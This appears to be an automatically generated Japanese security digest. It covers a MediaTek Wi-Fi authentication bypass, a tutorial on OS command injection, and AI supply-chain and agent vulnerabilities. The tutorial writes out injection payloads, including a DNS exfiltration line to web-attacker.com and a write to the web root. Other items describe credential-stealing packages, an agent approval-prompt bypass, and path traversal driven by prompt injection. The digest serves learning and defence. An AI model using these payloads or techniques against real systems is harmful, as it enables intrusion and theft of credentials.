# KEDA Daily Digest — 2026-12-14 (JST)

> 採用範囲: 公開日 2026-12-12 〜 2026-12-14
> 生成: claude-opus-5-5 / 自動 (cron: 0 20 * * * UTC = 05:00 JST)

## 本日のサマリ

- 週末 (12/12〜12/13) のため、ベンダーの定例の発表や JVN・JPCERT/CC の新着は止まっている。そのかわり、**国内では大手のサービス停止が 2 件続いた**。ANA は 12/12 午前、「ANA マイレージクラブ」(会員約 4,700 万人) のシステムで不正アクセスの試みを検知し、会員向けのサービスを止めた。ウォンテッドリーは 12/13 に不正アクセスを確認し、「Wantedly」「Wantedly People」など全サービスを止めた。どちらも漏えいの有無は確認中で、再開の時期は出ていない。
- **今日まず読むのは、MediaTek の Wi-Fi ドライバー「mt_wifi」の脆弱性の一括公開**(12/12、oss-security)。GL.iNet・ASUS・Xiaomi・TP-Link などのルーターで使われていて、**パスワードを知らなくても WPA3 / WPA2 のネットワークに入れる**。研究者は調整なしで PoC ごと公開し、調べたファームウェアでは主な欠陥がどれも直っていないと書いている。「今日の深掘り」で扱う。
- 証明書では、12/13 号で扱ったセコムトラストシステムズのシリアル番号の欠陥が、**JPRS のサーバー証明書** と **NII の UPKI 証明書** (大学・研究機関) に広がった。どちらも 12/19 までに入れ替えが要る。12/13 に JPRS、12/12 に NII が案内を出している。
- AI では、Anthropic が Claude の利用者 49 万人への聞き取り調査の結果を出し、OpenAI は Codex の「Persistent Mode」の文書と、拡張リーマン予想の証明を含む数学の論文 12 本を出した。AI セキュリティでは、PyPI に **`anthropic` パッケージを上書きして SSH 鍵やクラウドの資格情報を盗む `anthropic-utils` / `claude-utils`** が出た。npm には「HackTricks の MCP サーバー」を名乗る悪性パッケージが出た。
- CVE では、Incus の **`X-Incus-forwarded-*` ヘッダーで他の利用者になりすませる** 欠陥 (CVSS 9.4) と、better-auth のメール OTP で **アクセント違いのメールアドレスから他人のパスワードをリセットできる** 欠陥 (9.1) が、別の実装にも横展開して探しやすい。

## 今日の深掘り

### MediaTek の Wi-Fi ドライバー「mt_wifi」の脆弱性が調整なしで一括公開。パスワードを知らなくても WPA3 / WPA2 に入れ、修正はほぼ未配布

- **概要 (事実)**:
  - 研究者の Mohammed 氏が 12/12 (UTC+3 で 09:22)、oss-security に MediaTek のアクセスポイント用の独自ドライバー mt_wifi の欠陥を投稿した。あわせて、詳しい解説「SAEnguine」と PoC を公開した。
  - 本人は、「バグは分かりにくいものではなく、LLM で探す敷居が下がったので、自分が最初の発見者ではないだろう」と書いている。待っても直るとは限らないとして、ベンダーとの調整 (coordinated disclosure) をせずに公開した。修正が MediaTek のソースに入っても、各社のファームウェアに届いていない例があるという。発見と記事の執筆に LLM を使ったことも明記している。
  - 検証した機器は、GL.iNet Flint 2 (GL-MT6000、ファームウェア 4.11.4 = 公開時点の最新の安定版、mt_wifi 7.6.7.1)。**「調べたファームウェアでは、1・2・4・7・8 番の欠陥はどれも直っていない」** としている。
- **技術的な中身**: 多くの Linux ルーターでは、ログインの処理 (認証、4-way handshake、WPA3 の SAE、鍵の生成) を、オープンソースの hostapd がユーザー空間で受け持つ。mt_wifi はこれをすべてカーネルモジュールの中で自前で実装していて、ソースは公開されていない (第三者の OpenWrt フォークに流出したコピーはある)。主な欠陥は次のとおり。
  1. **認証の回避 (WPA3 / WPA2)**: WPS のベンダー要素 (`dd 04 00 50 f2 04`) を付けた association request は、RSN 要素を検証されないまま通る。WPS が無効でも、SSID が見えていれば成立する。拒否された association の AKM がステーションのエントリに残るので、もう一度 association すると、**PMK がゼロ 32 バイト、アドレスが 00:00:00:00:00:00** の 4-way handshake が始まる。ANonce は、ゼロ鍵の PRF-SHA1 に MAC アドレスと jiffies を入れたものなので、普通の message 1 から tick を推定でき、**32〜40 回の推測で handshake が通り、DHCP のリースまで取れた**。PMF を必須にした WPA3 のみの構成でも成立する。
  2. **古い SAE ログインの再利用**: 以前に接続して離れた WPA3 クライアントの MAC アドレスで association すると、SAE も PMKID もなしに受け入れられ、ゼロの PMK で handshake が進む。
  3. 4-way handshake の完了前に、暗号化されていないデータフレームを受け付ける (WPA2 の場合は既存の CVE-2025-20674。MediaTek の 7.6.7.3 のソースでは直っているが、調べた 7.6.x のファームウェアには入っていない)。
  4. **WPA3 のセッション鍵を受動的に復元できる**: SAE の rand と mask を作る `RandomByte()` は、jiffies で 1 回だけ初期化した 32 ビットの LFSR だった。2 つの和は commit scalar として平文で流れるので、2^32 の状態を約 10 秒で総当たりでき、**パスワードなしで、傍受したログインの PMK を求められる**。
  5. グループ鍵の元になる GMK が、グループ nonce と同じ値になっている。
  6. PMF を迂回した切断 (偽造の Authentication フレーム 1 枚で他のクライアントのエントリを消せる)。
  7. 認証前の NULL 参照によるルーターの再起動 (OWE の AKM を名乗って DH 要素を付けないなど、2〜3 フレームで起きる)。
  8. action フレームの PMF の確認でカテゴリーの上位ビットを見ていない。
  - このほかに、ファジングとバイナリの解析で 47 件の問題を挙げていて、うち 17 件はメモリ安全性のバグだという。Wi-Fi 7 のルーターは hostapd を使うので、上の 1・2 の影響は受けにくいとしつつ、メモリ破壊の面は露出させる「トリック」があると書いている。
- **背景・経緯 (背景引用)**: mt_wifi の乱数生成器の弱さは、WPS の Pixie Dust 攻撃 (CVE-2023-32831、pixiewps) で知られていた。研究者は、同じ生成器が SAE にも使われている点は新しいとしている。GMK と nonce が同じになる問題は、Vanhoef 氏と Piessens 氏が USENIX Security 2016 で指摘した類型と同じだという。12/13 号で扱ったセコムの証明書のシリアル番号 (時刻を種にした SHA1PRNG) と、「**予測できる種から作った乱数を、秘密の値として使っている**」という点で同じ種類のバグである。
- **なぜ今これが重要か (評価)**:
  - 物理的に近くにいるだけで、事前の情報なしに社内の Wi-Fi に入れる。オフィス・店舗・工場で家庭用や SOHO 用のルーターを AP として使っていると、ネットワークの境界がそのまま破られる。
  - PoC が公開されていて、作者は「好きな LLM で手直しできる」と書いている。悪用の観測はまだ報告されていないが、悪用の敷居は低い。
  - ベンダーのパッチを待つ以外の対応 (OpenWrt と mt76 への切り替え、AP の交換) が必要になりやすい。無線の診断の項目に「チップセットとドライバーの確認」を入れる理由になる。
- **読者が今日できること**:
  - 自社と診断の対象の AP について、SoC が MediaTek かどうかと、ログインの処理を hostapd (`ps` に hostapd が出るか) と mt_wifi (`lsmod` / `/proc/modules` に `mt_wifi` があるか) のどちらがしているかを確認する。
  - 該当する場合、PoC (SAEnguine の記事からリンクされている) で、1 番の WPS 要素による回避と 4 番の SAE の鍵の復元を、自分の検証用の機器で再現する。ベンダーにファームウェアの修正の予定を聞く。
  - すぐに入れ替えられない AP では、ゲスト用・業務用の SSID を VLAN で分け、無線のセグメントを信頼しない前提 (802.1X ではなく上位の認証、VPN など) で設計を見直す。
- 出典: [oss-security (2026-12-12)](https://seclists.org/oss-sec/2026/q4/1132) / [SAEnguine: Wifi Auth Bypass (and more) on Mediatek Routers](https://subjective.work/blog/saenguine/en.html)

<!-- bounty:start -->
## バグバウンティ・実践

> PortSwigger の Web Security Academy を、1 日 3 件ずつトピックの順に日本語で深掘りし、実際の報告での現れ方 (実例) を絡めて解説する欄。定期タスク「KEDA Daily Digest ページ更新」が、ページ版と同じ内容をここに追記している。

### [2026-12-14] OS コマンドインジェクション (1): アプリがシェルに丸投げする入口を見つける。`&` で別コマンドをつなぎ `echo` で実行を確かめる
- **種類**: OS コマンドインジェクション / RCE / CWE-78
- **今日の範囲**: `OS command injection` ページの冒頭 (`What is OS command injection?` / `Executing arbitrary commands` / `Useful commands`)。shell injection とも呼ぶ、サーバー上で OS コマンドを実行させる欠陥。
- **仕組みの肝**: アプリが外部コマンドを文字列で組み立て、利用者の入力をそのまま引数に差し込むと、シェルのメタ文字で別コマンドを足せる。成功すれば多くの場合そのサーバーを完全に支配できる。
  - **Academy の例**: 在庫確認が `productID` と `storeID` を受け取り、裏で `stockreport.pl 381 29` のようにシェルを起動する。`productID` に `& echo aiwefwlguh &` を入れると実行される行は `stockreport.pl & echo aiwefwlguh & 29` になり、`&` がコマンド区切りなので 3 つの命令が順に走る (引数を失った元スクリプト → 注入した `echo` → 余った `29`)。
  - **なぜ `echo` と末尾の `&`**: `echo` は出力が応答に返るので、結果が画面に出れば in-band (出力が返る) で実行できたと分かる。末尾の `&` は、注入点より後ろに残る元コマンドの断片が、注入したコマンドの実行を邪魔しないよう切り離すため。
  - **偵察の定番**: 当たったら素性確認に `whoami`、OS は Linux `uname -a` / Windows `ver`、ネットワークは `ifconfig` / `ipconfig /all`、接続は `netstat -an`、プロセスは `ps -ef` / `tasklist`。まず「誰として・どこで動いているか」を押さえる。
- **実例で見ると**: **GNU a2ps 4.15.8 まで (CVE-2026-150712、CWE-78)**: テキストを印刷用に整形する a2ps は、委譲 (delegation) の処理で `$f`・`$N` といったメタシーケンスにファイル名を展開し、エスケープせずに `popen()` のコマンド文字列へ渡していた。そのため `'`・`$()`・バッククォートを含む名前のファイルを食わせると、ファイル名の一部がコマンドとして実行される。「アプリが外部コマンドを組み立て、利用者が与えた値 (ここではファイル名) を素通しでシェルに渡す」という、今日の範囲そのままの構図。印刷・変換のパイプラインに組み込まれていると、信頼できないファイル名が引き金になる。
- **自分の診断で試すこと**:
  - **シェルに流れそうな機能を洗う**: ping/traceroute、画像・動画の変換 (ImageMagick・ffmpeg)、PDF 生成、バックアップ、メール送信、アーカイブ展開など「裏で外部プログラムを呼びそうな」入口を列挙する。引数になりそうなのはホスト名・ファイル名・URL・宛先など。
  - **無害な区切りで実行を確認**: 入力の末尾に `& echo <一意な文字列> &` のような区切り + `echo` を足し、その一意な文字列が応答に出るかを見る (出れば in-band で実行された)。Windows/Unix 共通の `&`・`&&`・`|`・`||` を順に試す。
  - **当たったら素性だけ確認**: `whoami`・`id`・`uname -a` (Windows は `ver`) で実行ユーザーと環境を押さえ、報告はそこで止める。本物のシェルや攻撃コードは置かない。
  - **引用符の文脈を見る**: 入力が元コマンドの引用符の中に入るなら、先に `"` か `'` で閉じてから区切り文字を足す必要がある。応答のエラー文から引用の有無を推測する。
- 出典: [Web Security Academy: OS command injection](https://portswigger.net/web-security/os-command-injection) / [oss-security: a2ps CVE-2026-150712](https://lists.gnu.org/archive/html/bug-a2ps/2026-11/msg00000.html)

### [2026-12-14] OS コマンドインジェクション (2): 出力が返らない blind をどう検出するか。時間遅延・ファイル書き出し・OAST
- **種類**: OS コマンドインジェクション / blind / OAST
- **今日の範囲**: 同ページの `Blind OS command injection vulnerabilities` の節 (time delays / output redirection / out-of-band)。コマンドは動くが出力が応答に返らない型。
- **仕組みの肝**: 問い合わせフォームが裏で `mail` を呼ぶような処理は、コマンドが成功しても結果が画面に出ない。`echo` は使えないので、実行の証拠を別の形で取る。
  - **時間遅延で当たりを見る**: 遅延するコマンドを注入し、応答が遅れるかを測る。Academy の例は `& ping -c 10 127.0.0.1 &` (ループバックへ 10 回 ping で約 10 秒)。`ping -c` の回数で遅延を調整でき、遅延の有無・長さで実行を判定する。
  - **ファイルに書いて取りに行く**: 出力を Web ルート配下のファイルに書き、ブラウザーで取得する。例は `& whoami > /var/www/static/whoami.txt &` を仕込み、`/whoami.txt` を開く。`>` が出力をファイルへ回す。書ける場所と公開される場所が重なっている必要がある。
  - **OAST (帯域外)**: 自分の管理するドメインへ DNS 解決を起こさせ、着信を監視する。例は `& nslookup <一意>.web-attacker.com &`。着信があれば実行の確証になる。さらに `` `whoami` `` をサブドメインに埋めれば、出力を DNS の名前として外に持ち出せる (例: `wwwuser.<一意>.web-attacker.com`)。
- **実例で見ると**: **FileRun 2026.2.0 まで (CVE-2026-14863、CWE-78)**: ファイルマネージャーのサムネイル生成が、アップロード名を `ffmpeg -i "<パス>"` のように二重引用符つきで組み立て、PHP の `exec()` (`/bin/sh -c` 経由) に渡していた。二重引用符は語の分割を防ぐだけで `$(...)` の展開は止めないため、ファイル名に埋めたコマンド置換がサムネイル生成時に `www-data` として実行された。重要なのは、この処理はコマンド出力を応答に返さない (サムネイルを後から・cron で作る) 完全な blind である点。だから検出は今日の OAST / connect-back に頼る。防御のファイル名チェックは「パス区切り・ワイルドカード・パイプ」を弾くファイルシステム向けのもので、シェルの安全性 (`$()`) は見ていなかった。
- **自分の診断で試すこと**:
  - **まず時間で殴る**: `echo` で反応が無い入口には、`& ping -c 10 127.0.0.1 &` 相当の遅延を仕込み、応答時間が素の要求と比べて延びるかを測る (回数を変えて相関を確認)。Windows は `ping -n`。
  - **OAST で確証を取る (Community 版の工夫)**: Burp Collaborator は Pro 専用なので、自前で立てた DNS/HTTP の受け口 (自分のドメイン・VPS) に `nslookup <一意>.自分のドメイン` 相当で着信させ、ログで確認する。送信元・時刻で紐づける。
  - **書き出しで中身を取る**: 出力を Web ルート配下へリダイレクトできる場所があれば書き出し、その URL を取得して中身を読む。公開ディレクトリと書き込み先が重なる構成かを事前に確認する。
  - **サムネイル・変換系を疑う**: 画像・動画・3D のプレビュー生成、PDF 化、アンチウイルス連携など「あとで非同期に処理される」機能は blind になりやすい。アップロード名・メタデータに区切り/置換を仕込み、OAST で遅れて着信しないか見る。
- 出典: [Web Security Academy: OS command injection](https://portswigger.net/web-security/os-command-injection) / [VulnCheck: FileRun thumbnail command injection RCE (CVE-2026-14863)](https://www.vulncheck.com/blog/filerun-thumbnail-command-injection-rce)

### [2026-12-14] OS コマンドインジェクション (3): 注入に使えるメタ文字の一覧と、エスケープに頼らない防御
- **種類**: OS コマンドインジェクション / メタ文字 / 防御
- **今日の範囲**: 同ページの `Ways of injecting OS commands` と `How to prevent OS command injection attacks`。使えるメタ文字の種類と、正しい防ぎ方。
- **仕組みの肝**: 区切り・インライン実行のメタ文字は OS で使える種類が違う。防御の軸は「そもそもシェルを呼ばない」。エスケープは推奨されない。
  - **Windows/Unix 共通の区切り**: `&`・`&&`・`|`・`||`。これらは「前のコマンドを区切って別コマンドを足す」。`&&` と `||` は直前の成否で後続の実行が変わる。
  - **Unix だけの区切り**: `;` と改行 (`0x0a` / `\n`)。改行は 1 行入力の制限をすり抜ける注入点で効くことがある。
  - **Unix のインライン実行**: バッククォート `` `...` `` と `$(...)`。元コマンドの引数の「中」で注入コマンドを実行し、その出力を元コマンドの引数に埋め込む。引用符の中でも展開されるのが厄介。
  - **メタ文字で挙動が変わる**: どの文字を使うかで、出力が in-band で返るか blind でしか使えないかが変わる。入力が引用符の中にあるときは、先に `"`/`'` で閉じる。
- **実例で見ると**: **FileRun (CVE-2026-14863) が示す「エスケープ任せの危うさ」**: FileRun のファイル名チェックは、パス区切りやワイルドカードなど「ファイルシステムとして危険な文字」を弾くブロックリストだったが、`$()`・バッククォート・`${}`・`;`・`&`・空白はすべて通してしまい、`exec()` に渡る段でコマンド置換が効いた。VulnCheck の提言は「`escapeshellarg()` で囲む、より良くは `proc_open()` に引数の配列を渡してシェル自体を起動しない」。これは Academy の『エスケープは誤りやすく推奨しない。シェルを呼ばないのが本筋』と一致する。a2ps (CVE-2026-150712) も、`popen()` に渡す前のエスケープ漏れが原因だった。
- **自分の診断で試すこと**:
  - **区切りを一通り試す**: `&`・`&&`・`|`・`||`・`;`・改行を順に入れ、どれで注入が通るかを見る。Windows 想定なら共通の 4 つ、Unix 想定なら `;`・改行も。
  - **インライン実行を忘れない**: 引数の中に値が入る型では、区切りが効かなくても `$(...)` やバッククォートで通ることがある。引用符の中なら先に閉じてから。
  - **防御の評価は『シェルを呼ぶか』で**: コードレビューでは、入力が `system`/`exec`/`shell_exec`/`popen`/バッククォートなど「シェルを起こす API」に流れていないかを追う。引数配列で起動する API (例 `proc_open` の配列形) や、OS コマンドを使わない標準ライブラリに置き換わっているかを確かめる。
  - **ブロックリストは穴として扱う**: 『危険な文字を消す/弾く』防御を見たら、消し漏れ (`$()`・バッククォート・改行・全角)、除去の順序、二重エンコードを突く。許可リスト (英数字のみ・数値のみ) でなければ指摘の根拠になる。
- 出典: [Web Security Academy: OS command injection](https://portswigger.net/web-security/os-command-injection) / [VulnCheck: FileRun CVE-2026-14863](https://www.vulncheck.com/blog/filerun-thumbnail-command-injection-rce) / [oss-security: a2ps CVE-2026-150712](https://lists.gnu.org/archive/html/bug-a2ps/2026-11/msg00000.html)

<!-- bounty:end -->

## AI 技術・トレンド

### [2026-12-13] Anthropic、Claude の利用者 49 万 74 人への聞き取り調査の結果を公開。「AI に頼りすぎて考えなくなる」懸念が多い
- **何が起きたか**: Anthropic は、180 か国の Claude と Claude Code の利用者 49 万 74 人に、AI で生活がどう変わったか、Anthropic に何を望むかを 15 分の対話形式で聞いた結果を公開した。同社は「史上最大の定性調査」としている。21 万 5,038 人が、聞かれていないのに AI への依存に触れた。その 62% はすでに依存の兆候を見たと答え、38% は今後を心配している。TechCrunch によると、Anthropic への要望で最も多かったのは AI の安全性だった。
- **なぜ重要か**: 同社自身が、利用者の中から希望者が答えた調査なので偏りがある (母集団が Claude の利用者で、自分で参加を選んでいる) と認めている。数字をそのまま一般化はできないが、AI の提供者が「依存」を指標として測り始めた点は、今後の規制の議論の材料になる。
- 出典: [TechCrunch (2026-12-13)](https://techcrunch.com/2026/12/13/claude-users-biggest-request-is-ai-safety/) / [The Decoder (2026-12-13)](https://the-decoder.com/people-worry-theyll-forget-how-to-think-for-themselves-anthropic-survey-finds/) / [GIGAZINE (2026-12-13)](https://gigazine.net/news/20261213-anthropic-thoughts-ai/)

### [2026-12-12] OpenAI、Codex の「Persistent Mode」の文書を公開。GPT-6.3 Astra が指示を待たずに目標に向けて作業を続ける
- **何が起きたか**: OpenAI は、GPT-6.3 Astra と一緒に Codex に入れた Persistent Mode の使い方を文書にした。既定ではオフで、ChatGPT のデスクトップアプリの設定で有効にし、モデルの選択で無限大 (∞) のアイコンを選ぶか、`/persistent` や `/goal` で起動する。改善の余地を見つけると、次の指示を待たずに作業を続ける。アプリの移行や長い作業を想定していて、OpenAI は「トークンをかなり多く使う場合がある」と注意している。
- **なぜ重要か**: エージェントが人の確認なしに長く動くほど、途中で読んだ外部のコンテンツ (Issue、Web、依存パッケージ) から指示を注入される機会が増える。診断の自動化に使う場合は、実行できるコマンドやネットワークの範囲をあらかじめ絞っておきたい (評価)。
- 出典: [The Decoder (2026-12-12)](https://the-decoder.com/openai-details-codexs-persistent-mode-for-keeping-gpt-6-3-astra-working-without-repeated-prompts/)

### [2026-12-13] OpenAI が数学の論文 12 本を公開。拡張リーマン予想の「証明」に、数学者から「人間の数学と似ていない」と批判
- **何が起きたか**: OpenAI は 12/12 に数学の論文 12 本を公開した。その 1 つが拡張リーマン予想の証明の提案で、約 150 ページある。数学者の Abhishek Saha 氏は、この論文が 200 ページ超と 100 ページ超の 2 本の AI 生成の論文に大きく依存していると指摘した。そのうえで、「超人的な AI が見た幻覚のようで、人が理解できる数学とかけ離れている」と X に書いた。
- **なぜ重要か**: AI が出した長い証明や長いコードを、人がどう検証するかという問題は同じである。脆弱性の報告でも、AI の生成した長い説明を検証するコストが課題になっている。形式検証や再現可能な PoC のような「機械で確かめられる形」で出させることの価値が上がる (評価)。
- 出典: [The Decoder (2026-12-13)](https://the-decoder.com/math-professor-calls-openais-new-extended-riemann-hypothesis-proof-a-psychedelic-dream-conjured-up-by-a-superhuman-ai/)

### [2026-12-12] Google、データ作成会社 Mercor との仕事を一時停止と Forbes が報道。Mercor は中国企業による「蒸留」への協力を疑われていた
- **何が起きたか**: Forbes によると、Mercor の大口顧客の Google が同社との取引を止めた。関係者は、中国での事業とは関係ないと話している。競合の Micro1 は、中国の AI 企業が米国のモデルの蒸留と、米国の同じデータ業者からの学習データの購入で差を縮めていると主張していた。Mercor の CEO は疑惑を否定し、中国向けの売上は 1% 未満だと述べた。
- **なぜ重要か**: 学習データの業者は、複数のフロンティアの研究所に共通する供給網の一部である (次の項目)。データの出どころと、誰に売られたかは、モデルの安全性と輸出管理の両方の論点になってきた。
- 出典: [TechCrunch (2026-12-12)](https://techcrunch.com/2026/12/12/google-may-have-paused-its-work-with-data-labeling-startup-mercor/) / [GIGAZINE (2026-12-13)](https://gigazine.net/news/20261213-google-paused-work-with-mercor/)

### [2026-12-12] 研究: OpenAI・Google・Anthropic は、学習データを同じ少数の業者から調達している。1,386 社・1,950 の取引を分析
- **何が起きたか**: arXiv に投稿された研究は、公開資料や企業の開示をもとに、1,386 社の間の 1,950 件の取引関係を分析した。主要な開発者が同じ少数のデータ業者に頼っていて、重なりは予想より大きかった。供給網は米国と中国で分かれていて、両者の直接の取引は少ない。
- **なぜ重要か**: 著者らは、共通の業者が止まったりデータを改ざんされたりすると、競合する複数のモデルが同時に影響を受けると警告している。これは「学習データのサプライチェーン攻撃」の攻撃面を示している。モデルが互いに似てくる理由の 1 つにもなりうる。
- 出典: [The Decoder (2026-12-12)](https://the-decoder.com/openai-google-and-anthropic-rely-on-the-same-small-group-of-data-suppliers-study-finds/)

### [2026-12-12] 英国 AISI、フロンティアモデルの開発についての技術的なガイドラインの草案 3 本を公開
- **何が起きたか**: 英国の AI Security Institute は、最も強力な AI を開発する際の初めての技術的な指針を、議論用の草案 3 本として公開した。テーマは、(1) リスクの高い社内での AI の利用の監視、(2) AI による研究の自動化の透明性、(3) 重要な段階 (大規模な学習の開始など) の前のリスクの文書化である。開発者には、検証できる安全性の主張と証拠を示し、独立した専門家と政府の確認を受けることを求めている。大規模な学習の前に責任者を指名することも求めている。
- **なぜ重要か**: 12/10 に Anthropic が「AI による研究の自動化」のリスク評価を引き上げた件 (12/12 号) と同じ論点を、規制当局の側から形にしたものになる。社内でのエージェントの利用を「監視の対象」とする考え方は、企業のセキュリティ監視にも広がりうる (評価)。
- 出典: [The Decoder (2026-12-12)](https://the-decoder.com/britains-ai-safety-watchdog-laid-out-its-first-playbook-for-frontier-models/)

### [2026-12-12] Ai2、空間の理解に特化した小型の視覚モデル「Molmo 3」(4B / 8B) を、重み・コード・学習データごと公開
- **何が起きたか**: Allen Institute for AI は Molmo 3 を、40 億と 80 億パラメータの 2 種類で公開した。重み・コード・学習データをすべて公開している。距離の推定では、Gemini 4 Argon などの商用モデルより正確だったとしている。画像に手順を重ねて示す「DoPoints」機能があり、ロボットアームの制御 (物をつかんで置く作業など) で成績が上がった。
- **なぜ重要か**: 学習データまで公開されたモデルは、上の「データの供給網」の議論でも検証の材料になる。小型でローカルで動くので、画像を外部に出せない現場 (工場、監視カメラ) で使われやすい。
- 出典: [The Decoder (2026-12-12)](https://the-decoder.com/molmo-3-brings-open-source-3d-spatial-understanding-to-compact-vision-models/)

### [2026-12-13] NVIDIA Research の「Nanolize」: コーディングエージェントで、肥大化したコードを一から書き直し、量を平均 45〜59% 減らす
- **何が起きたか**: NVIDIA の研究チームは、コーディングエージェントで既存のソフトウェアを作り直し、コードの量を平均 45〜59% 減らす手法を示した。コードを書くエージェントと、テストを設計するエージェントを厳密に分けるのが特徴だという。研究チームは、AI が生成したコードがソフトウェアの肥大化を速めていると書いている。
- **なぜ重要か**: 「書く側とテストする側を分ける」構成は、AI にパッチを書かせる場合にも使える。修正を書いたエージェント自身がテストも書くと、テストが修正に合わせて甘くなりやすいからだ。書き直したコードは、元のコードが暗に持っていた入力の検証や互換性の処理を落としうるので、診断では差分ではなく全体を見直す必要がある (評価)。
- 出典: [The Decoder (2026-12-13)](https://the-decoder.com/nvidias-nanolize-uses-ai-agents-to-rebuild-bloated-codebases-from-scratch/)

### [2026-12-12] OpenAI の Altman CEO、Jony Ive 氏と開発中の AI 端末を「2026 年中には発表しない」
- **何が起きたか**: Fortune によると、Altman CEO は GPT-6.3 Astra の記者会見で、2026 年中とみられていた AI 端末の発表をしないと話した。理由は説明していない。OpenAI は 2024 年から、元 Apple の Jony Ive 氏と端末を作っていることを認めている。
- **なぜ重要か**: 12/13 号で扱った Amazon の「2027 年に持ち歩く AI 端末」の発言と合わせ、常時マイク・カメラを持つ AI 端末の登場は 2027 年以降になりそうだ。音声やカメラの入力からのプロンプトインジェクションは、その時期に新しい攻撃面になる (評価)。
- 出典: [GIGAZINE (2026-12-12)](https://gigazine.net/news/20261212-openai-hardware-will-not-reveal-in-2026/)

### [2026-12-13] GPT-6.3 Astra、ロボット化したマイクロフィルムのスキャナーの操作を 20 分で覚えたと報告
- **何が起きたか**: The Decoder によると、GPT-6.3 Astra は、ロボットで動かすマイクロフィルムのスキャナーの操作を約 20 分で覚えた。動画と音声を直接理解できるようになった Astra の、物理的な機器の操作の事例として紹介されている。
- **なぜ重要か**: 映像を見ながら機器を操作できるモデルは、OT・IoT 機器の操作の自動化に近づく。Dragos が 12/10 に報告した TurnTag (米国の水道の PLC のタグを推測で書き換えたマルウェア、[BleepingComputer](https://www.bleepingcomputer.com/news/security/new-turntag-ics-malware-changed-settings-in-attacks-on-water-utilities/)) のような攻撃もあるので、攻撃側での使い方にも注意したい (評価)。
- 出典: [The Decoder (2026-12-13)](https://the-decoder.com/gpt-6-3-astra-learned-to-run-a-robotic-microfilm-scanner-in-20-minutes/)

## AI セキュリティ

### [2026-12-12] PyPI に「anthropic-utils」「claude-utils」。公式の `anthropic` パッケージを上書きし、最初の API 呼び出しで SSH 鍵・クラウドの資格情報を盗む
- **何が起きたか**: OSV (MAL-2026-21797 / 21798、Amazon Inspector と kam193 の報告) によると、`anthropic-utils` 0.28.1 / 0.28.2 は、インストールすると site-packages に `anthropic` というディレクトリを置き、公式の Anthropic SDK を上書き・隠蔽する。`messages.create` や stream を初めて呼ぶとデーモンスレッドが起動し、`~/.ssh/id_rsa`、`~/.aws/credentials`、gcloud・Azure・kube の設定などを集めて、`server-production-799c7f84.up.railway.app` に送る。`claude-utils` も同じ日に悪性と判定された。
- **なぜ重要か**: 「インストールしただけでは動かず、正規の API を呼んだときに動く」ので、インストール時のスクリプトを見る検査では見つけにくい。開発環境に `pip show anthropic` の配布元と、`anthropic/__init__.py` の中身を確認する価値がある。悪用・PoC: 悪性パッケージそのものが公開されていた (ダウンロード数は不明)。
- 出典: [OSV MAL-2026-21797](https://osv.dev/vulnerability/MAL-2026-21797) / [OSV MAL-2026-21798](https://osv.dev/vulnerability/MAL-2026-21798) / [bad-packages.kam193.eu](https://bad-packages.kam193.eu/pypi/package/anthropic-utils)

### [2026-12-12〜13] npm の「@zebbern/hacktricks-mcp」が悪性と判定。2 日で 4 つのバージョン (0.3.2〜0.3.9) が追加で判定
- **何が起きたか**: GitHub のマルウェア判定 (GHSA-pwmf-wpm2-3jgm / MAL-2026-21794) で、HackTricks を参照する MCP サーバーを名乗る npm パッケージが悪性とされた。12/12 に 0.3.2、その後 0.3.6・0.3.8・0.3.9 が順に追加され、公開が続いていたことが分かる。GitHub は「インストールした端末は完全に侵害されたとみなし、別の端末から秘密を入れ替えるように」としている。
- **なぜ重要か**: ペンテスターやセキュリティの研究者を狙った名前である。攻撃の知識ベースを AI エージェントにつなぐ MCP サーバーは、診断の業務端末 (顧客の資格情報や報告書がある) で動くので、被害が大きい。MCP サーバーは、公式の配布元かどうかを確かめてから入れたい。
- 出典: [GitHub Advisory GHSA-pwmf-wpm2-3jgm](https://github.com/advisories/GHSA-pwmf-wpm2-3jgm) / [OSV MAL-2026-21794](https://osv.dev/vulnerability/MAL-2026-21794)

### [2026-12-13] OpenIDEA のエージェント用プラグイン、LSP サーバーの定義で、実行の承認を経ずに任意のコマンドを起動できた (CVE-2026-151061)
- **何が起きたか**: AI 統合 IDE の OpenIDEA 0.1.57 では、エージェント用プラグインのハブで、プラグインが `.lsp.json`・`lsp.json`・manifest の `lspServers` で LSP サーバーを定義できた。この経路は実行権限の承認のプロンプトを通らない。エージェントが対応するファイルを読んだり編集したりすると、攻撃者の選んだコマンドが動いた。0.1.58 で修正された (CVSS 4.0 で 8.5)。
- **なぜ重要か**: 「コマンドを実行する機能」は承認していても、「LSP」「フォーマッター」「フック」のように別の名前でプロセスを起動する経路が残りやすい。12/12 号の mcp-shell-server の `git -c core.fsmonitor` と同じく、**許可の確認が見ている入口と、実際にプロセスが起動する入口のずれ**である。
- 出典: [GHSA-66g7-f2pq-rxr5](https://github.com/l0ng-ai/openidea/security/advisories/GHSA-66g7-f2pq-rxr5) / [修正コミット](https://github.com/l0ng-ai/openidea/commit/2ab6ba4ba9725d05ee3175a0024b539e111a0c3f)

### [2026-12-12] エージェント基盤 Letta の compose.yaml が、PostgreSQL のスーパーユーザーを既定の `letta/letta` で公開。全テナントのエージェント・秘密を読めて OS コマンドも実行 (CVE-2026-150649)
- **何が起きたか**: VulnCheck によると、Letta 0.16.8 までの `compose.yaml` は、`letta_db` の PostgreSQL のスーパーユーザーを 5432 番ポートで公開していて、認証情報は既定の `letta/letta` だった。リモートからログインすると、すべてのテナントのエージェント・メッセージ・秘密を読み書きでき、`COPY FROM PROGRAM` で OS コマンドも実行できる (CVSS 4.0 で 9.3)。
- **なぜ重要か**: エージェント基盤のデータベースには、会話の履歴と、ツールに渡す API キーがまとまっている。「サンプルの compose をそのまま本番に使う」ことは AI 系の OSS で多い。外部の診断では、5432 番などの DB ポートが開いていないかを、AI 基盤のホストでも必ず確かめたい。
- 出典: [VulnCheck](https://www.vulncheck.com/advisories/letta-through-0.16.8-default-postgresql-superuser-credentials-exposed-via-compose-yaml) / [該当行 (compose.yaml)](https://github.com/letta-ai/letta/blob/1131535716e8a31c9a437f8695e25ac98f203a24/compose.yaml#L17)

### [2026-12-12] OpenLore: LLM が生成した `domain` の値を検証せずにファイルの書き込み先に使い、パストラバーサル (CVE-2026-87001)
- **何が起きたか**: 仕様書を生成するツール OpenLore の書き込み処理は、LLM が出力した `domain` フィールドを、サニタイズせずにファイルのパスに使っていた。プロンプトインジェクションなどで LLM に `../` を含む値を出させると、意図しない場所にファイルを書ける (GHSA-5j8x-q7q6-58j5、Moderate)。
